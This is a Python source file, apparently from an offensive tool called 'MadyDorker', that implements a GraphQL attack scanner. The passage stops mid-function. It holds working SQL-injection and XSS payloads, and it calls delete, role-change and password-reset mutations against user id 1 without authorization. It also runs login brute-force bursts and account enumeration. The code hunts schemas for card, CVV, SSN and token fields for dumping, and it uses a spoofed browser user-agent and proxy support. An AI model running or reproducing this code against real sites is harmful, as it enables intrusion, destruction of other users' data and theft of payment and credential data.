"""
MadyDorker v7.7 — GraphQL Injection Scanner v2.0

Tests for:
- Introspection enabled (full schema dump)
- GraphQL injection in query arguments
- Batch query abuse (100 queries in one request)
- Field suggestion abuse (info leak)
- Mutation brute-force (create admin, reset password)
- Nested query DoS detection
- Authorization bypass via direct object reference
- v2.0: Auto-dump sensitive types (card/SSN/password fields)
- v2.0: Subscription DoS probe (WebSocket flood)
- v2.0: Severity classification
"""

import asyncio
import aiohttp
import hashlib
import json
import re
import secrets
import time
from dataclasses import dataclass, field
from typing import List, Optional, Dict
from urllib.parse import urlparse, urljoin

from loguru import logger


@dataclass
class GraphQLResult:
    url: str
    vulnerable: bool = False
    technique: str = ""
    confidence: float = 0.0
    details: str = ""
    schema_data: dict = field(default_factory=dict)
    sensitive_types: List[str] = field(default_factory=list)
    severity: str = ""
    data_dumped: List[str] = field(default_factory=list)


# GraphQL endpoints to probe
GRAPHQL_PATHS = [
    "/graphql",
    "/graphql/v1",
    "/api/graphql",
    "/gql",
    "/query",
    "/api/v1/graphql",
    "/graphql/api",
    "/v1/graphql",
    "/v2/graphql",
]

# Introspection query (full schema)
INTROSPECTION_QUERY = {
    "query": """
    query IntrospectionQuery {
      __schema {
        queryType { name }
        mutationType { name }
        types {
          name
          kind
          fields {
            name
            type { name kind ofType { name kind } }
            args { name type { name kind } }
          }
        }
      }
    }
    """
}

# Sensitive type/field names to look for in schema
SENSITIVE_NAMES = {
    "card", "credit_card", "creditCard", "payment", "billing",
    "password", "secret", "token", "api_key", "apiKey",
    "ssn", "social_security", "cvv", "cvc", "pan",
    "stripe", "braintree", "paypal", "admin", "role",
    "privateKey", "private_key", "accessToken", "access_token",
    "refreshToken", "refresh_token", "jwt", "auth",
}

# Field names that indicate card-like data
CARD_FIELD_NAMES = {
    "cardNumber", "card_number", "ccNumber", "cc_number",
    "pan", "primaryAccountNumber", "fullCardNumber",
    "cvv", "cvc", "cvv2", "securityCode",
    "expiryDate", "expiry_date", "expMonth", "expYear",
    "cardholderName", "cardholder", "nameOnCard",
}

AUTH_ERROR_KEYWORDS = {
    "unauthorized", "forbidden", "not allowed", "permission denied",
    "access denied", "authentication", "auth required", "login required",
}

RATE_LIMIT_KEYWORDS = {
    "too many requests", "rate limit", "throttle", "retry-after",
    "slow down", "request limit", "temporarily blocked", "cooldown",
    "captcha", "account locked", "too many attempts",
}

ENUMERATION_KEYWORDS = {
    "already exists", "not found", "does not exist", "email is taken",
    "email available", "account found", "account not found", "invalid email",
    "user not found", "user exists", "no account", "unknown user",
}


class GraphQLScanner:
    """GraphQL vulnerability and misconfiguration scanner."""

    def __init__(self, timeout: int = 15, max_concurrent: int = 10,
                 user_agent: Optional[str] = None, proxy: Optional[str] = None,
                 check_mutation_rate_limit: bool = True,
                 check_email_enumeration: bool = True,
                 check_auth_bruteforce: bool = True,
                 check_unauth_creation: bool = True,
                 check_mutation_flood: bool = True,
                 probe_burst_rate_limit: int = 8,
                 probe_burst_auth: int = 8,
                 probe_burst_flood: int = 6):
        self.timeout = timeout
        self.semaphore = asyncio.Semaphore(max_concurrent)
        self.user_agent = user_agent or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36"
        )
        self.proxy = proxy
        self.check_mutation_rate_limit = check_mutation_rate_limit
        self.check_email_enumeration = check_email_enumeration
        self.check_auth_bruteforce = check_auth_bruteforce
        self.check_unauth_creation = check_unauth_creation
        self.check_mutation_flood = check_mutation_flood
        self.probe_burst_rate_limit = max(1, min(20, int(probe_burst_rate_limit)))
        self.probe_burst_auth = max(1, min(20, int(probe_burst_auth)))
        self.probe_burst_flood = max(1, min(20, int(probe_burst_flood)))

    async def scan(self, url: str, session: aiohttp.ClientSession,
                   waf_name: Optional[str] = None) -> List[GraphQLResult]:
        """Run all GraphQL tests. Auto-discovers GraphQL endpoints."""
        self._waf_name = waf_name  # v7.8: WAF-aware routing (stored for logging)
        results: List[GraphQLResult] = []
        
        # Step 1: Find GraphQL endpoint
        gql_url = await self._find_endpoint(url, session)
        if not gql_url:
            return results

        # Step 2: Test introspection
        schema_data = None
        intro_result = await self._test_introspection(gql_url, session)
        if intro_result:
            results.append(intro_result)
            schema_data = intro_result.schema_data

        # Step 3: Test batch query abuse
        batch_result = await self._test_batch_queries(gql_url, session)
        if batch_result:
            results.append(batch_result)

        # Step 4: Test field suggestion abuse
        suggest_result = await self._test_field_suggestions(gql_url, session)
        if suggest_result:
            results.append(suggest_result)

        # Step 5: Test query argument injection
        inject_result = await self._test_query_injection(gql_url, session)
        if inject_result:
            results.append(inject_result)

        # Step 6: v5.0 — Schema-aware per-field injection testing
        if schema_data:
            field_results = await self._test_per_field_injection(
                gql_url, session, schema_data
            )
            results.extend(field_results)

        # Step 7: v5.0 — Mutation IDOR testing
        if schema_data and schema_data.get("mutations"):
            mutation_results = await self._test_mutation_idor(
                gql_url, session, schema_data
            )
            results.extend(mutation_results)

        # Step 7b: Sensitive mutation throttling (credential/email/cart abuse)
        if self.check_mutation_rate_limit and schema_data and schema_data.get("operation_fields", {}).get("mutations"):
            throttle_result = await self._test_sensitive_mutation_rate_limit(
                gql_url, session, schema_data
            )
            if throttle_result:
                results.append(throttle_result)

        # Step 7c: Email enumeration patterns
        if self.check_email_enumeration and schema_data and schema_data.get("operation_fields"):
            enum_result = await self._test_email_enumeration(
                gql_url, session, schema_data
            )
            if enum_result:
                results.append(enum_result)

        # Step 7d: Auth brute-force / credential stuffing vectors
        if self.check_auth_bruteforce and schema_data and schema_data.get("operation_fields", {}).get("mutations"):
            brute_result = await self._test_auth_bruteforce(
                gql_url, session, schema_data
            )
            if brute_result:
                results.append(brute_result)

        # Step 7e: Unauthenticated resource creation + flood vectors
        if self.check_unauth_creation and schema_data and schema_data.get("operation_fields", {}).get("mutations"):
            creation_results = await self._test_unauthenticated_resource_creation(
                gql_url, session, schema_data
            )
            results.extend(creation_results)

        # Step 8: v5.0 — Nested query DoS detection
        dos_result = await self._test_nested_dos(gql_url, session, schema_data)
        if dos_result:
            results.append(dos_result)

        # Step 9: Persisted query / APQ abuse
        apq_result = await self._test_apq_abuse(gql_url, session)
        if apq_result:
            results.append(apq_result)

        # Step 10: Directive injection
        directive_result = await self._test_directive_injection(gql_url, session)
        if directive_result:
            results.append(directive_result)

        # Step 11: Field-by-field introspection (when full introspection disabled)
        if not schema_data:
            partial_result = await self._test_partial_introspection(gql_url, session)
            if partial_result:
                results.append(partial_result)

        # Step 12: Alias-based batching (bypasses array-batch limits)
        alias_result = await self._test_alias_batching(gql_url, session)
        if alias_result:
            results.append(alias_result)

        # Step 13: Fragment spread cycle (infinite loop DoS)
        cycle_result = await self._test_fragment_cycle(gql_url, session)
        if cycle_result:
            results.append(cycle_result)

        # Step 14 (v2.0): Auto-dump sensitive types
        if schema_data and intro_result and intro_result.sensitive_types:
            dump_results = await self.dump_sensitive_types(gql_url, session, schema_data)
            results.extend(dump_results)

        # Step 15 (v2.0): Subscription DoS probe
        sub_result = await self._test_subscription_dos(gql_url, session)
        if sub_result:
            results.append(sub_result)

        # v2.0: Classify severity on all results
        for r in results:
            if not r.severity:
                r.severity = self.classify_severity(r)

        return results

    async def _find_endpoint(self, url: str, session: aiohttp.ClientSession) -> Optional[str]:
        """Auto-discover GraphQL endpoint (POST and GET)."""
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        # Check if URL itself is a GraphQL endpoint
        if any(p in parsed.path.lower() for p in ("/graphql", "/gql", "/query")):
            return url

        # Probe common paths with POST first, fall back to GET
        for path in GRAPHQL_PATHS:
            probe_url = urljoin(base, path)
            try:
                query = {"query": "{ __typename }"}
                # POST probe
                async with self.semaphore:
                    async with session.post(
                        probe_url,
                        json=query,
                        headers={
                            "User-Agent": self.user_agent,
                            "Content-Type": "application/json",
                        },
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=5)
                    ) as resp:
                        if resp.status in (200, 400):
                            body = await resp.text(errors="ignore")
                            if '"data"' in body or '"errors"' in body:
                                logger.info(f"[GraphQL] Found endpoint (POST): {probe_url}")
                                return probe_url
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                pass

            try:
                # GET probe — some endpoints only accept GET with query param
                from urllib.parse import urlencode as _ue
                get_url = f"{probe_url}?{_ue({'query': '{ __typename }'})}"
                async with self.semaphore:
                    async with session.get(
                        get_url,
                        headers={"User-Agent": self.user_agent},
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=5)
                    ) as resp:
                        if resp.status in (200, 400):
                            body = await resp.text(errors="ignore")
                            if '"data"' in body or '"errors"' in body:
                                logger.info(f"[GraphQL] Found endpoint (GET): {probe_url}")
                                return probe_url
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                continue

        return None

    async def _send_gql(self, url: str, session: aiohttp.ClientSession,
                         query_data: dict) -> Optional[dict]:
        """Send GraphQL query, return parsed JSON response (including error responses)."""
        status, data, _ = await self._send_gql_with_status(url, session, query_data)
        if status in (200, 400) and isinstance(data, dict):
            return data
        return None

    async def _send_gql_with_status(
        self,
        url: str,
        session: aiohttp.ClientSession,
        query_data: dict,
    ) -> tuple[int, Optional[dict], str]:
        """Send GraphQL query and return HTTP status + parsed JSON/raw body."""
        headers = {
            "User-Agent": self.user_agent,
            "Content-Type": "application/json",
            "Accept": "application/json",
        }
        try:
            async with self.semaphore:
                async with session.post(
                    url, json=query_data, headers=headers,
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    body = await resp.text(errors="ignore")
                    parsed: Optional[dict] = None
                    try:
                        raw_json = json.loads(body) if body else None
                        if isinstance(raw_json, dict):
                            parsed = raw_json
                    except Exception:
                        parsed = None
                    return resp.status, parsed, body
        except Exception as e:
            logger.debug(f"GraphQL request error: {e}")
        return 0, None, ""

    @staticmethod
    def _type_to_string(type_obj: dict) -> str:
        """Convert nested GraphQL type object to a compact string."""
        if not type_obj:
            return "Unknown"
        kind = type_obj.get("kind")
        name = type_obj.get("name")
        of_type = type_obj.get("ofType") or {}
        if kind == "NON_NULL":
            return f"{GraphQLScanner._type_to_string(of_type)}!"
        if kind == "LIST":
            return f"[{GraphQLScanner._type_to_string(of_type)}]"
        return name or kind or "Unknown"

    @staticmethod
    def _unwrap_type(type_obj: dict) -> dict:
        """Resolve GraphQL NON_NULL/LIST wrappers to the underlying type."""
        resolved = type_obj or {}
        while resolved and resolved.get("kind") in ("NON_NULL", "LIST"):
            resolved = resolved.get("ofType") or {}
        return resolved

    @staticmethod
    def _has_auth_error(data: Optional[dict], body: str = "") -> bool:
        """Heuristic for authorization/authentication failures."""
        hay = (json.dumps(data) if data else body).lower()
        return any(k in hay for k in AUTH_ERROR_KEYWORDS)

    @staticmethod
    def _is_rate_limited(status: int, data: Optional[dict], body: str = "") -> bool:
        """Heuristic for endpoint-level anti-abuse protections."""
        if status == 429:
            return True
        hay = (json.dumps(data) if data else body).lower()
        return any(k in hay for k in RATE_LIMIT_KEYWORDS)

    @staticmethod
    def _response_signature(status: int, data: Optional[dict], body: str = "") -> str:
        """Normalize a response into a stable signature for diffing."""
        raw = json.dumps(data, sort_keys=True) if data else body
        normalized = raw.lower()
        normalized = re.sub(r"[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,}", "<email>", normalized)
        normalized = re.sub(r"\b\d{5,}\b", "<num>", normalized)
        normalized = re.sub(r"[\"'](?:[a-f0-9]{16,}|[a-z0-9_-]{24,})[\"']", '"<token>"', normalized)
        normalized = re.sub(r"\s+", " ", normalized).strip()[:2500]
        return hashlib.md5(f"{status}:{normalized}".encode()).hexdigest()

    def _build_operation_fields(self, schema: dict) -> dict:
        """Extract query/mutation field metadata from introspection schema."""
        types = schema.get("types", []) or []
        by_name = {t.get("name"): t for t in types if t.get("name")}
        operation_fields: Dict[str, List[dict]] = {"queries": [], "mutations": []}

        for op_key, out_key in (("queryType", "queries"), ("mutationType", "mutations")):
            op_type_name = (schema.get(op_key) or {}).get("name")
            if not op_type_name:
                continue
            op_type = by_name.get(op_type_name) or {}
            for field_obj in (op_type.get("fields") or []):
                resolved = self._unwrap_type(field_obj.get("type") or {})
                args = []
                for arg in (field_obj.get("args") or []):
                    arg_type = arg.get("type") or {}
                    args.append({
                        "name": arg.get("name", ""),
                        "type": self._type_to_string(arg_type),
                        "base_type": (self._unwrap_type(arg_type).get("name")
                                      or self._unwrap_type(arg_type).get("kind", "Unknown")),
                    })
                operation_fields[out_key].append({
                    "name": field_obj.get("name", ""),
                    "returns_object": resolved.get("kind") in ("OBJECT", "INTERFACE", "UNION"),
                    "args": args,
                })
        return operation_fields

    def _arg_literal(self, arg_name: str, base_type: str,
                     nonce: str = "", email_value: Optional[str] = None) -> str:
        """Build a safe GraphQL argument literal from an argument name/type."""
        name_l = (arg_name or "").lower()
        base_l = (base_type or "").lower()

        if base_l in ("int", "float") or any(k in name_l for k in ("count", "qty", "quantity", "amount")):
            return "1"
        if base_l == "boolean":
            return "false"

        if "email" in name_l:
            value = email_value or f"probe_{nonce}@example.invalid"
        elif any(k in name_l for k in ("password", "pass", "passwd")):
            value = f"WrongPass!{nonce}"
        elif any(k in name_l for k in ("username", "user", "login")):
            value = f"probe_user_{nonce}"
        elif any(k in name_l for k in ("token", "otp", "code")):
            value = "000000"
        elif any(k in name_l for k in ("id", "userid", "user_id")):
            value = "1"
        elif any(k in name_l for k in ("cart", "order", "item", "sku", "product")):
            value = f"TEST-{nonce or 'SKU'}"
        else:
            value = f"probe_{nonce or 'x'}"
        return json.dumps(value)

    def _build_operation_query(
        self,
        field_obj: dict,
        operation: str,
        nonce: str = "",
        email_value: Optional[str] = None,
    ) -> str:
        """Build a minimal valid query/mutation call for a field."""
        args = field_obj.get("args") or []
        arg_parts = []
        for arg in args[:4]:  # Keep requests small
            arg_name = arg.get("name", "")
            base_type = arg.get("base_type", "String")
            arg_parts.append(f"{arg_name}: {self._arg_literal(arg_name, base_type, nonce, email_value)}")
        args_blob = f"({', '.join(arg_parts)})" if arg_parts else ""
        fname = field_obj.get("name", "")
        if field_obj.get("returns_object"):
            return f"{operation} {{ {fname}{args_blob} {{ __typename }} }}"
        return f"{operation} {{ {fname}{args_blob} }}"

    async def _test_introspection(self, url: str,
                                   session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test if introspection is enabled — reveals full API schema."""
        data = await self._send_gql(url, session, INTROSPECTION_QUERY)
        if not data or "data" not in data:
            return None

        schema = data.get("data", {}).get("__schema", {})
        if not schema:
            return None

        types = schema.get("types", [])
        if not types:
            return None

        # Analyze schema for sensitive types/fields
        sensitive_found = []
        card_fields_found = []
        mutation_names = []

        for t in types:
            name = t.get("name", "")
            if name.startswith("__"):
                continue  # Skip introspection types
            
            # Check type name
            name_lower = name.lower()
            for sensitive in SENSITIVE_NAMES:
                if sensitive.lower() in name_lower:
                    sensitive_found.append(name)
                    break

            # Check field names
            for f in (t.get("fields") or []):
                fname = f.get("name", "")
                fname_lower = fname.lower()
                for sensitive in SENSITIVE_NAMES:
                    if sensitive.lower() in fname_lower:
                        sensitive_found.append(f"{name}.{fname}")
                        break
                if fname in CARD_FIELD_NAMES or fname_lower in {s.lower() for s in CARD_FIELD_NAMES}:
                    card_fields_found.append(f"{name}.{fname}")

        # Check mutations
        mutation_type = schema.get("mutationType", {})
        if mutation_type:
            for t in types:
                if t.get("name") == mutation_type.get("name"):
                    for f in (t.get("fields") or []):
                        mutation_names.append(f.get("name", ""))

        operation_fields = self._build_operation_fields(schema)

        result = GraphQLResult(
            url=url,
            vulnerable=True,
            technique="GraphQL introspection enabled",
            confidence=0.90 if sensitive_found else 0.70,
            details=(
                f"Schema: {len(types)} types, "
                f"{len(sensitive_found)} sensitive fields, "
                f"{len(card_fields_found)} card-related fields, "
                f"{len(mutation_names)} mutations"
            ),
            schema_data={
                "types_count": len(types),
                "mutations": mutation_names[:20],
                "type_names": [t.get("name") for t in types if not t.get("name", "").startswith("__")][:50],
                "operation_fields": operation_fields,
            },
            sensitive_types=sensitive_found[:50],
        )

        if card_fields_found:
            result.confidence = 0.95
            result.details += f" | ⚠️ CARD FIELDS: {', '.join(card_fields_found[:10])}"

        return result

    async def _test_batch_queries(self, url: str,
                                   session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test if server accepts batch queries (DoS/brute-force vector)."""
        batch = [
            {"query": "{ __typename }"} for _ in range(10)
        ]

        try:
            async with self.semaphore:
                async with session.post(
                    url,
                    json=batch,
                    headers={
                        "User-Agent": self.user_agent,
                        "Content-Type": "application/json",
                    },
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    if resp.status == 200:
                        body = await resp.json(content_type=None)
                        if isinstance(body, list) and len(body) >= 5:
                            return GraphQLResult(
                                url=url,
                                vulnerable=True,
                                technique="GraphQL batch query abuse",
                                confidence=0.75,
                                details=f"Server accepts batch of {len(body)} queries — "
                                        f"brute-force and DoS vector",
                            )
        except Exception as _exc:
            logger.debug(f"Suppressed Exception: {_exc}")
            pass

        return None

    async def _test_field_suggestions(self, url: str,
                                       session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test if server leaks field names via suggestions in error messages."""
        # Send query with intentionally wrong field name close to sensitive ones
        probe_queries = [
            {"query": '{ user { passwor } }'},
            {"query": '{ users { creditCar } }'},
            {"query": '{ payment { cardNumbe } }'},
            {"query": '{ admin { secre } }'},
        ]

        suggestions_found = []
        for q in probe_queries:
            data = await self._send_gql(url, session, q)
            if data and "errors" in data:
                for err in data["errors"]:
                    msg = err.get("message", "")
                    # GraphQL servers often suggest: "Did you mean 'password'?"
                    suggest_match = re.findall(
                        r"[Dd]id you mean ['\"]?(\w+)['\"]?", msg
                    )
                    if suggest_match:
                        suggestions_found.extend(suggest_match)
                    # Also check for "Cannot query field ... on type ..."
                    field_match = re.findall(
                        r"Cannot query field ['\"]?(\w+)['\"]? on type ['\"]?(\w+)['\"]?",
                        msg
                    )
                    if field_match:
                        for field_name, type_name in field_match:
                            suggestions_found.append(f"{type_name}.{field_name}")

        if suggestions_found:
            top_suggestions = sorted(set(suggestions_found))[:10]
            return GraphQLResult(
                url=url,
                vulnerable=True,
                technique="GraphQL field suggestion leak",
                confidence=0.65,
                details=f"Suggestions revealed: {', '.join(top_suggestions)}",
            )

        return None

    async def _test_query_injection(self, url: str,
                                     session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test for injection in GraphQL query arguments."""
        injection_queries = [
            # SQLi in argument
            {
                "query": '{ user(id: "1\' OR \'1\'=\'1") { id } }',
                "detect": ["sql", "syntax", "mysql", "postgresql", "error"],
            },
            # NoSQL injection
            {
                "query": '{ user(id: {"$ne": null}) { id } }',
                "detect": ["mongo", "bson", "operator"],
            },
            # IDOR — try fetching user 1 (admin)
            {
                "query": '{ user(id: 1) { id email role } }',
                "detect": ["admin", "root", "superuser"],
            },
        ]

        for inj in injection_queries:
            data = await self._send_gql(url, session, {"query": inj["query"]})
            if data:
                body_str = json.dumps(data).lower()
                for keyword in inj["detect"]:
                    if keyword in body_str:
                        return GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique="GraphQL query argument injection",
                            confidence=0.70,
                            details=f"Keyword '{keyword}' in response to: {inj['query'][:80]}",
                        )

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: SCHEMA-AWARE PER-FIELD INJECTION
    # ═══════════════════════════════════════════════════════════════

    def _build_query_for_type(self, type_name: str, schema_types: list,
                               arg_value: str = "1", depth: int = 0) -> Optional[str]:
        """Build a GraphQL query string for a given type from introspection data."""
        if depth > 2:
            return None
        for t in schema_types:
            if t.get("name") != type_name:
                continue
            fields = t.get("fields") or []
            if not fields:
                return None
            # Pick scalar fields (non-object)
            scalar_fields = []
            for f in fields[:10]:  # Limit fields
                ftype = f.get("type", {})
                kind = ftype.get("kind", "")
                inner = ftype.get("ofType", {}) or {}
                if kind in ("SCALAR", "ENUM") or inner.get("kind") in ("SCALAR", "ENUM"):
                    scalar_fields.append(f["name"])
            if not scalar_fields:
                scalar_fields = [fields[0]["name"]]
            return " ".join(scalar_fields)
        return None

    async def _test_per_field_injection(
        self, url: str, session: aiohttp.ClientSession, schema_data: dict
    ) -> List[GraphQLResult]:
        """Schema-aware per-field injection testing.
        
        Uses introspection data to generate targeted queries with SQLi/XSS
        payloads in each argument of each query/mutation field.
        """
        results: List[GraphQLResult] = []

        # Get the full schema from a fresh introspection (we need args)
        data = await self._send_gql(url, session, INTROSPECTION_QUERY)
        if not data or "data" not in data:
            return results

        schema = data.get("data", {}).get("__schema", {})
        types = schema.get("types", [])
        query_type_name = (schema.get("queryType") or {}).get("name", "Query")

        # Find the Query type
        query_type = None
        for t in types:
            if t.get("name") == query_type_name:
                query_type = t
                break

        if not query_type:
            return results

        sqli_payloads = [
            "1' OR '1'='1",
            "1 UNION SELECT null--",
            '" OR 1=1--',
        ]
        xss_payloads = [
            '<script>alert(1)</script>',
            '"><img src=x onerror=alert(1)>',
        ]
        injection_payloads = sqli_payloads + xss_payloads

        tested = 0
        for field_def in (query_type.get("fields") or []):
            if tested >= 15:  # Limit per-field tests
                break
            fname = field_def.get("name", "")
            if fname.startswith("__"):
                continue

            args = field_def.get("args") or []
            if not args:
                continue

            # Build return fields
            ftype = field_def.get("type", {})
            type_name = (ftype.get("name") or
                         (ftype.get("ofType") or {}).get("name") or "")
            return_fields = self._build_query_for_type(type_name, types)
            if not return_fields:
                return_fields = "id"  # Fallback

            for arg in args[:3]:
                arg_name = arg.get("name", "")
                arg_type = (arg.get("type") or {}).get("name", "String")
                
                if arg_type in ("Int", "Float", "Boolean"):
                    continue  # Skip non-string args for injection

                for payload in injection_payloads:
                    query = f'{{ {fname}({arg_name}: "{payload}") {{ {return_fields} }} }}'
                    resp = await self._send_gql(url, session, {"query": query})
                    if resp:
                        body_str = json.dumps(resp).lower()
                        # Check for SQLi indicators
                        sqli_indicators = [
                            "syntax error", "mysql", "postgresql", "sqlite",
                            "ora-", "unclosed quotation", "sql",
                        ]
                        xss_indicators = [
                            "<script>", "onerror=", "alert(1)",
                        ]
                        for indicator in sqli_indicators:
                            if indicator in body_str:
                                results.append(GraphQLResult(
                                    url=url,
                                    vulnerable=True,
                                    technique=f"GraphQL per-field SQLi ({fname}.{arg_name})",
                                    confidence=0.80,
                                    details=f"SQLi indicator '{indicator}' in {fname}({arg_name})",
                                ))
                                tested = 999  # Stop testing
                                break
                        for indicator in xss_indicators:
                            if indicator in body_str:
                                results.append(GraphQLResult(
                                    url=url,
                                    vulnerable=True,
                                    technique=f"GraphQL per-field XSS ({fname}.{arg_name})",
                                    confidence=0.75,
                                    details=f"XSS reflected in {fname}({arg_name})",
                                ))
                                break
                    tested += 1

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: MUTATION IDOR TESTING
    # ═══════════════════════════════════════════════════════════════

    async def _test_mutation_idor(
        self, url: str, session: aiohttp.ClientSession, schema_data: dict
    ) -> List[GraphQLResult]:
        """Test mutations for IDOR (Insecure Direct Object Reference).
        
        Attempts to call mutations that modify other users' data using
        guessable IDs, and checks if authorization is properly enforced.
        """
        results: List[GraphQLResult] = []
        mutations = schema_data.get("mutations", [])
        if not mutations:
            return results

        # Dangerous mutation patterns
        dangerous_patterns = [
            (r"delete|remove|destroy", "destructive"),
            (r"update|edit|modify|change", "modification"),
            (r"create|add|new|register", "creation"),
            (r"admin|promote|role|permission|grant", "privilege_escalation"),
            (r"password|reset|token|secret", "credential"),
        ]

        tested = 0
        for mutation_name in mutations[:20]:
            if tested >= 10:
                break

            # Check if mutation matches dangerous patterns
            category = None
            for pattern, cat in dangerous_patterns:
                if re.search(pattern, mutation_name, re.I):
                    category = cat
                    break

            if not category:
                continue

            # Try calling mutation with IDOR payloads
            idor_payloads = [
                # Try to modify user 1 (often admin)
                f'mutation {{ {mutation_name}(id: 1) {{ id }} }}',
                f'mutation {{ {mutation_name}(userId: 1) {{ id }} }}',
                f'mutation {{ {mutation_name}(input: {{id: 1}}) {{ id }} }}',
                # Try numeric IDOR
                f'mutation {{ {mutation_name}(id: "1") {{ id }} }}',
            ]

            for payload in idor_payloads:
                resp = await self._send_gql(url, session, {"query": payload})
                if resp:
                    body_str = json.dumps(resp)
                    has_data = resp.get("data") and resp["data"].get(mutation_name)
                    has_no_auth_error = not any(
                        kw in body_str.lower()
                        for kw in ["unauthorized", "forbidden", "not allowed",
                                   "permission denied", "access denied", "authentication"]
                    )
                    
                    if has_data and has_no_auth_error:
                        results.append(GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique=f"GraphQL mutation IDOR ({category})",
                            confidence=0.75,
                            details=f"Mutation '{mutation_name}' accepted IDOR payload without auth error",
                        ))
                        break  # One IDOR per mutation is enough

                tested += 1

        return results

    async def _test_sensitive_mutation_rate_limit(
        self, url: str, session: aiohttp.ClientSession, schema_data: dict,
    ) -> Optional[GraphQLResult]:
        """Check if high-risk mutations enforce anti-abuse throttling."""
        mutations = schema_data.get("operation_fields", {}).get("mutations", [])
        if not mutations:
            return None

        sensitive = [
            m for m in mutations
            if re.search(
                r"(login|signin|token|password|reset|forgot|register|signup|"
                r"subscribe|newsletter|cart|checkout|order|create)",
                m.get("name", ""),
                re.I,
            )
        ][:4]
        if not sensitive:
            return None

        burst_size = self.probe_burst_rate_limit
        for field_obj in sensitive:
            rate_limited = 0
            processed = 0
            fname = field_obj.get("name", "")
            for i in range(burst_size):
                nonce = secrets.token_hex(3) + str(i)
                query = self._build_operation_query(field_obj, "mutation", nonce=nonce)
                status, data, body = await self._send_gql_with_status(url, session, {"query": query})
                if status == 0:
                    continue
                if self._is_rate_limited(status, data, body):
                    rate_limited += 1
                elif status in (200, 400, 401, 403):
                    processed += 1

            if processed >= 6 and rate_limited == 0:
                return GraphQLResult(
                    url=url,
                    vulnerable=True,
                    technique="GraphQL sensitive mutation missing rate limit",
                    confidence=0.82,
                    details=(
                        f"Mutation '{fname}' handled {processed}/{burst_size} rapid requests "
                        f"with no throttle/lockout indicators"
                    ),
                )

        return None

    async def _test_email_enumeration(
        self, url: str, session: aiohttp.ClientSession, schema_data: dict,
    ) -> Optional[GraphQLResult]:
        """Detect account/email enumeration via response-differential behavior."""
        operations = []
        operation_fields = schema_data.get("operation_fields", {})
        for field_obj in operation_fields.get("queries", []):
            operations.append(("query", field_obj))
        for field_obj in operation_fields.get("mutations", []):
            operations.append(("mutation", field_obj))

        candidates = []
        for op, field_obj in operations:
            name = field_obj.get("name", "")
            args = field_obj.get("args") or []
            if not any("email" in (a.get("name", "").lower()) for a in args):
                continue
            if not re.search(r"(email|exists|available|forgot|reset|login|register|token|user)", name, re.I):
                continue
            candidates.append((op, field_obj))

        if not candidates:
            return None

        domain = urlparse(url).netloc.split(":")[0] or "example.com"
        probe_existing = f"admin@{domain}"
        probe_random = f"nouser_{secrets.token_hex(4)}@{domain}"

        for op, field_obj in candidates[:4]:
            q1 = self._build_operation_query(field_obj, op, nonce="enum1", email_value=probe_existing)
            q2 = self._build_operation_query(field_obj, op, nonce="enum2", email_value=probe_random)

            s1, d1, b1 = await self._send_gql_with_status(url, session, {"query": q1})
            s2, d2, b2 = await self._send_gql_with_status(url, session, {"query": q2})
            if s1 == 0 or s2 == 0:
                continue

            sig1 = self._response_signature(s1, d1, b1)
            sig2 = self._response_signature(s2, d2, b2)
            if sig1 == sig2:
                continue

            body_mix = (json.dumps(d1) + " " + json.dumps(d2) + " " + b1 + " " + b2).lower()
            keyword_hits = [k for k in ENUMERATION_KEYWORDS if k in body_mix]
            if keyword_hits or (s1 != s2):
                return GraphQLResult(
                    url=url,
                    vulnerable=True,
                    technique="GraphQL email enumeration",
                    confidence=0.78 if keyword_hits else 0.68,
                    details=(
                        f"Field '{field_obj.get('name', '')}' returned distinguishable responses "
                        f"for two email probes"
                        + (f" (keywords: {', '.join(sorted(set(keyword_hits))[:3])})" if keyword_hits else "")
                    ),
                )

        return None

    async def _test_auth_bruteforce(
        self, url: str, session: aiohttp.ClientSession, schema_data: dict,
    ) -> Optional[GraphQLResult]:
        """Check credential-stuffing/brute-force resistance on auth mutations."""
        mutations = schema_data.get("operation_fields", {}).get("mutations", [])
        if not mutations:
            return None

        auth_mutations = []
        for m in mutations:
            name = m.get("name", "")
            args = m.get("args") or []
            arg_names = " ".join(a.get("name", "").lower() for a in args)
            if re.search(r"(login|signin|auth|token|session|otp|verify|password|reset)", name, re.I):
                if any(k in arg_names for k in ("password", "pass", "email", "username", "token", "otp", "code")):
                    auth_mutations.append(m)

        if not auth_mutations:
            return None

        for field_obj in auth_mutations[:3]:
            processed = 0
            limited = 0
            lockout_signals = 0
            fname = field_obj.get("name", "")

            for i in range(self.probe_burst_auth):
                nonce = secrets.token_hex(2) + str(i)
                query = self._build_operation_query(field_obj, "mutation", nonce=nonce)
                status, data, body = await self._send_gql_with_status(url, session, {"query": query})
                if status == 0:
                    continue
                if self._is_rate_limited(status, data, body):
                    limited += 1
                if status in (200, 400, 401, 403):
                    processed += 1
                mix = (json.dumps(data) if data else body).lower()
                if any(k in mix for k in ("account locked", "lockout", "captcha", "too many attempts")):
                    lockout_signals += 1

            auth_processed_threshold = max(3, self.probe_burst_auth - 2)
            if processed >= auth_processed_threshold and limited == 0 and lockout_signals == 0:
                return GraphQLResult(
                    url=url,
                    vulnerable=True,
                    technique="GraphQL auth brute-force / credential stuffing vector",
                    confidence=0.80,
                    details=(
                        f"Auth mutation '{fname}' accepted {processed} rapid invalid attempts "
